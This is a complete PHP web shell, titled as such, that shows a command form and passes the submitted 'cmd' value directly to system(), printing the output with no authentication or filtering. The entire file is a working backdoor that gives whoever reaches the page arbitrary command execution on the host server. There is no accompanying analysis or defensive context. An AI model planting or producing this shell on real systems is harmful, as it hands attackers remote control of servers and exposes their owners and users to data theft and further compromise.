<?php
echo '<h2>PHP WebShell</h2>';
echo '<form action="" method="GET">';
echo 'Command: <input type="text" name="cmd" size="50">';
echo '<input type="submit" value="Execute">';
echo '</form>';
echo '<pre>';
if (isset($_GET['cmd'])) {
    system($_GET['cmd']);
}
echo '</pre>';
?>